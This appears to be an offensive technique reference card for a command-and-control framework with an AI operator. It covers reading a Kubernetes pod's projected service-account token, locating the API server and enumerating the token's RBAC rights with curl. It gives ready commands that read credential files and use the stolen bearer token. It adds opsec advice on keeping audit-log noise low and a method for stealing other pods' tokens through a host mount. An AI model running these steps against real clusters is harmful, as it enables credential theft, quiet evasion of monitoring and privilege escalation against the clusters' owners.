---
name: Kubernetes Pod Service Account and API Access
category: credential-access
subcategories: [kubernetes, k8s, service-account, projected-token, rbac, api-server]
tradecraft_tags: [kubernetes, k8s, pod, service-account, token, jwt, rbac, api-server, kubectl, container]
mitre_attack:
  - id: T1528
    name: Steal Application Access Token
  - id: T1613
    name: Container and Resource Discovery
source:
  url: https://kubernetes.io/docs/tasks/configure-pod-container/configure-service-account/
  license: Public reference
  maintained: true
binary_type: none
binary_filename: ""
supported_os: [linux]
architecture: [x64, arm64]
privilege_required: user
network_required: true
detection_signal: |
  Reading the pod's own projected token is local and quiet. API-server requests are logged by the
  Kubernetes audit log (when configured) and attributed to the service account; unusual verbs or
  resources (listing secrets, reading other namespaces) stand out there. The API server's own access
  logs also record the client.
usage_examples:
  - description: Read the pod's own projected service-account token
    args: "cat /var/run/secrets/kubernetes.io/serviceaccount/token"
  - description: The pod's namespace and the cluster CA
    args: "cat /var/run/secrets/kubernetes.io/serviceaccount/namespace; ls -la /var/run/secrets/kubernetes.io/serviceaccount/"
  - description: Where the API server is
    args: "env | grep KUBERNETES"
  - description: Ask the API what this token may do (needs curl in the image)
    args: "curl -sk -H \"Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)\" https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT/apis/authorization.k8s.io/v1/selfsubjectrulesreviews"
opsec_notes: |
  The token read is local to the pod and quiet. Every API call is attributable to the service
  account in the Kubernetes audit log. A self-subject rules review is the quietest way to learn
  the token's rights without probing each resource and generating forbidden-access noise.
gotchas: |
  This is a TECHNIQUE REFERENCE and names no payload. Every read and every API request is a task on
  the callback (Poseidon `run`/`cat`/`curl`, Apollo `shell`, Merlin `run`); Sage never opens a
  connection to the cluster itself. If a pod uses a mounted host root (see the awareness reference),
  other pods' tokens may also be reachable under the node's kubelet directory.

  The token grants only what RBAC binds to its service account. Having the token is not having
  cluster admin. Nothing is "read" until a task's output shows it; a token file existing is not a
  successful API call.
related_ttps: [container-foothold-awareness, container-host-filesystem-reach]
alternatives: []
common_args: {}
last_updated: 2026-12-16
---

# Kubernetes Pod Service Account and API Access

A reference for a callback inside a Kubernetes pod. A pod normally mounts a projected service-account
token; that token authenticates to the cluster API as the pod's service account, limited by RBAC.

## 1. Find the pod's own token

```bash
ls -la /var/run/secrets/kubernetes.io/serviceaccount/
cat /var/run/secrets/kubernetes.io/serviceaccount/token      # the JWT
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace  # the pod's namespace
# ca.crt beside them is the cluster CA for verifying the API server.
```

If that directory is absent, the pod's service account may have `automountServiceAccountToken: false`;
there is then no token to use from this pod.

## 2. Find the API server

```bash
env | grep KUBERNETES
# KUBERNETES_SERVICE_HOST and KUBERNETES_SERVICE_PORT give the in-cluster API address,
# reachable as https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT
# or https://kubernetes.default.svc from inside the cluster network.
```

## 3. Learn what the token may do (quietest first)

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
API="https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT"
CA=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt

# A single call that returns the token's own allowed verbs/resources in its namespace:
curl -s --cacert $CA -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -X POST \
  "$API/apis/authorization.k8s.io/v1/selfsubjectrulesreviews" \
  -d '{"kind":"SelfSubjectRulesReview","apiVersion":"authorization.k8s.io/v1","spec":{"namespace":"'"$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)"'"}}'
```

Prefer this review over listing resources blindly: it names the rights without a burst of
forbidden-access audit events.

## Full Reference

### If the image has no curl

Minimal container images (BusyBox, distroless, scratch) often lack `curl`, `kubectl` and even a full
shell. Options, in order of preference:

- Use the payload's own HTTP capability if it has one.
- Upload a static `kubectl` or a small static client as a Mythic task, then run it (ask the operator;
  installing a tool in a ceded-access container is a visible, approvable step).
- If only `wget` is present, it may still do a token-authenticated GET against the API.

Do not write inline scripts that depend on fragile shell quoting; write the script to a file on the
target and run it (this is the general container execution guidance), or upload a binary.

### What the token can and cannot do

The token authenticates as the pod's service account. RBAC role bindings decide what it may read or
change — often nothing beyond its own namespace, sometimes a specific secret or configmap, rarely the
whole cluster. A default service account with no bindings can usually do almost nothing against the
API. Treat "has a token" and "can read secret X" as separate facts, each proven only by an API call
whose output you saw.

### Other pods' tokens via a host mount

If this pod can see the node root (see Container Foothold Awareness), other pods' projected tokens
live under `/<hostmount>/var/lib/kubelet/pods/<pod-uid>/volumes/kubernetes.io~projected/…`. Reading
another pod's token lets you act as a different, possibly more privileged, service account. This is
token theft (T1528) and depends on the node mount being the real node root and readable by your uid.
